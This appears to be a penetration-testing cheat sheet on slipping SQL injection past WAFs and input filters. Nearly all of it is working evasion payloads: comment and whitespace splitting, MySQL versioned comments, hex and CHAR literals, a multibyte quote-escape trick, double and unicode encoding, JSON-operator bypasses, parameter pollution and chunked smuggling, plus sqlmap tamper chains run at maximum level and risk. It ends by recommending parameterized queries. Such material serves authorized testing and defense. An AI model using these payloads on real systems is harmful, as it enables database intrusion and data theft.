# WAF, Filter & Defense Bypass

Most "fixed" SQLi is a **blacklist/WAF**, not a prepared statement. The winning strategy
is a **parser mismatch**: craft input the WAF (and any sanitizer) doesn't recognize as SQL
but the DBMS still executes. Fingerprint the WAF and DBMS first, then climb this ladder.
Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> ⚑ **Methodology:** change one dimension at a time (keyword form → spacing → encoding →
> logic) so you learn *what* the filter keys on. Keep a FALSE baseline to avoid
> false-positives. If a WAF blocks on the response, use time/OOB so a block doesn't hide
> the signal.

---

## 1. Comments — split, hide, and smuggle keywords

**▸ Inline `/**/` ★.** Replaces spaces and breaks keyword signatures.
```sql
UN/**/ION/**/SE/**/LECT   ·   SELECT/**/1   ·   /**/OR/**/1=1
```

**▸ MySQL versioned comments `/*!...*/` ★.** The content *executes* only on MySQL, so a
WAF that strips comments, or doesn't model them, misses live keywords. Add a version gate
to target a minimum version.
```sql
/*!50000UNION*//*!50000SELECT*/1,2,3
0/*!50000UNION*/SELECT(1),(2)
/*!UNION*//*!SELECT*/user()
```

**▸ Comment-in-keyword padding.** Nest a comment mid-token where the parser tolerates it
(MySQL function-name space rules).
```sql
COUNT/**/(*)   ·   extractvalue/**/(1,...)
```

---

## 2. Whitespace & token separation

**▸ Alternate whitespace bytes.** `%09` tab, `%0a` LF, `%0b` vtab, `%0c` FF, `%0d` CR,
`%a0` (and `%u00a0`) are accepted as separators by many parsers/stacks.
```
UNION%0aSELECT%0a1   ·   SELECT%09name%0aFROM%0ausers
```

**▸ Parenthesis separation (no spaces at all) ★.** Wrap operands so no whitespace is
needed — defeats "space blocked" and many regexes.
```sql
UNION(SELECT(1),(2),(3))
OR(1)=(1)
WHERE(id)=(1)
```

**▸ Comment-as-space.** `/**/` anywhere a space is required (see §1).

---

## 3. Case, keyword mangling & logical equivalents

**▸ Case randomization ★.** Keywords are case-insensitive; regex blacklists often aren't.
```sql
uNiOn SeLeCt   ·   SeLeCt
```

**▸ Keyword-splitting via duplication (filter that strips once).** If the WAF *removes*
`SELECT`, embed it so removal reassembles it.
```sql
SELSELECTECT   ·   UNIUNIONON   ·   ororder
```
⚑ Only works against naive "replace `union`→''` " filters — test the filter's behaviour.

**▸ Logical/operator equivalents ★.** Dodge blocked keywords/operators.
```sql
&& for AND   ·   || for OR (non-MSSQL)   ·   | / & bitwise
= blocked → LIKE / RLIKE / REGEXP / <=> / IN   ·   > blocked → NOT BETWEEN 0 AND ‹x›
' OR 1 blocked → ' OR 2>1  /  ' OR 'a'<'b'  /  ' OR true--
```

**▸ Null-safe & implicit truthiness.** `'1'` is truthy; use expressions a keyword-filter
won't catch: `' OR 1-- -`, `' || 1-- -`, `'=' `.

---

## 4. Quote-less & literal-free payloads

**▸ Hex string literals (MySQL/MSSQL) ★.** No quotes at all.
```sql
WHERE name=0x61646d696e           -- MySQL/MSSQL: 'admin'
UNION SELECT 0x61,0x62
```

**▸ `CHAR`/`CHR` reconstruction ★.** Build every needed string from char codes — defeats
quote and keyword filters.
```sql
CHAR(97,100,109,105,110)                     (MySQL/MSSQL)
chr(97)||chr(100)||chr(109)                  (PG/Oracle)
```

**▸ `CONCAT`/`CONCAT_WS`/`||` to assemble delimiters.** Avoid literal `'~'`/`':'`.
```sql
CONCAT(0x7e,‹data›,0x7e)   ·   CONCAT_WS(0x3a,user,pass)   ·   chr(58)
```

**▸ Multibyte / charset quote-escape bypass (`%bf%27`).** On GBK/latin1 mismatches the
app's `\`-escaper consumes a lead byte, freeing your quote.
```
%bf%27 OR 1=1-- -        (becomes 縗' …)
```

---

## 5. Encoding layers

**▸ URL / double-URL encoding ★.** WAF decodes once, app decodes twice (or vice-versa).
```
%27        → '          %2527 → %27 → '
UNION%2520SELECT         (double-encoded space)
```

**▸ Unicode / overlong / full-width.** Some stacks normalize full-width or accept unicode
homoglyphs/whitespace the WAF regex misses.
```
％75 (full-width u)  ·  %u0027  ·  %c0%a7 overlong
```

**▸ Mixed encodings in one request.** Combine hex literals + URL-encoding + comments so no
single decode pass reveals the full statement to the WAF.

---

## 6. Scientific notation, dots & tokenizer confusion

**▸ Scientific-notation / float glue (MySQL).** `1.e(...)`/`.1` adjacency fuses tokens.
```sql
1.e(SELECT 1)   ·   1.0UNION SELECT   ·   .1UNION
```

**▸ Backtick-tokenization (MySQL).** Backticks delimit identifiers and can separate tokens
without spaces.
```sql
UNION`SELECT`...   ·   SELECT`a`FROM`t`
```

---

## 7. JSON-based bypass (modern, high-signal) ★

Valid SQL expressed through **JSON operators/functions** that WAF SQL parsers historically
didn't model (Claroty Team82, 2022). Patch status varies by WAF version/ruleset — still
works against outdated deployments.
```sql
-- PostgreSQL containment:   '{"b":2}'::jsonb <@ '{"a":1,"b":2}'::jsonb
-- PostgreSQL @> :           '{"a":1}'::jsonb @> '{"a":1}'::jsonb
-- MySQL:                    JSON_EXTRACT('{"id":14}','$.id')=14
-- SQLite:                   '{"a":2,"c":[4,5,{"f":7}]}' -> '$.c[2].f' = 7
```
[Claroty: JS-ON Security-OFF](https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf) ·
[OWASP CRS: a rule to prevent SQL in JSON](https://coreruleset.org/20230222/a-new-rule-to-prevent-sql-in-json/).

---

## 8. Request-shape bypasses (where the payload travels)

**▸ HTTP Parameter Pollution (HPP) ★.** Duplicate the param; some stacks concatenate the
values (ASP.NET joins with `,`; PHP/last-wins varies). Split the payload so each fragment
is benign.
```
?id=1/*&id=*/UNION/*&id=*/SELECT/*&id=*/1,2--
```

**▸ Content-type swap / JSON re-encode.** Resend a form param as a JSON body (or vice
versa); a WAF rule bound to one content-type won't inspect the other. Combine with §7.

**▸ Multipart body smuggling.** Place the payload in a `multipart/form-data` field (and
play with the part's `Content-Type`/boundary); some WAFs parse multipart weakly.

**▸ Chunked transfer-encoding.** Split the body across chunks (`sqlmap --chunked`) so the
WAF never sees the full string in one buffer.

**▸ Verb/param-source swap.** Move the param between query string, body, and headers; WAF
coverage and app parsing often differ per source.

---

## 9. Logic-layer evasions

**▸ Avoid the classic signatures.** `OR 1=1`, `UNION SELECT`, `' OR '1'='1` are the most
heavily signatured strings. Prefer `OR 2>1`, `OR 'z'>'a'`, `UNION(SELECT ...)`, numeric
contexts, and the error/time/OOB channels that need no `OR`.

**▸ Comment the tail without `--`/`#`.** Balance quotes instead:
`' OR '1'='1` leaves the trailing quote matched, so no comment is needed.

**▸ Shrink the fingerprint.** Every added bypass token is more for the WAF to catch — use
the *minimal* mutation that works, then stop.

---

## 10. Tooling the bypass

- **sqlmap tampers** — chain them; list with `--list-tampers`. High-value for SQLi:
  `space2comment`, `space2plus`, `space2hash`, `between` (`>`→`NOT BETWEEN`), `charencode`,
  `charunicodeencode`, `randomcase`, `versionedkeywords`/`versionedmorekeywords` (MySQL
  `/*!*/`), `equaltolike`, `concat2concatws`, `apostrophemask`, `modsecurityversioned`,
  `0x2char`, `commalesslimit`, `commalessmid`.
  ```
  --tamper=between,randomcase,space2comment --level=5 --risk=3 --random-agent --chunked
  ```
  ⚑ Too many tampers mutate payloads into invalid SQL — add them one or two at a time and
  watch for broken injections.
- **Burp Intruder / Turbo Intruder** — fuzz encodings and comment placements fast.
- **nuclei / custom** — detect WAF vendor (`wafw00f`) to pick targeted evasions.

> The durable defense you're documenting against: parameterized queries make all of the
> above moot. A WAF bypass is a finding *and* a reason to recommend prepared statements +
> least-privilege DB accounts, not just a WAF-rule update.
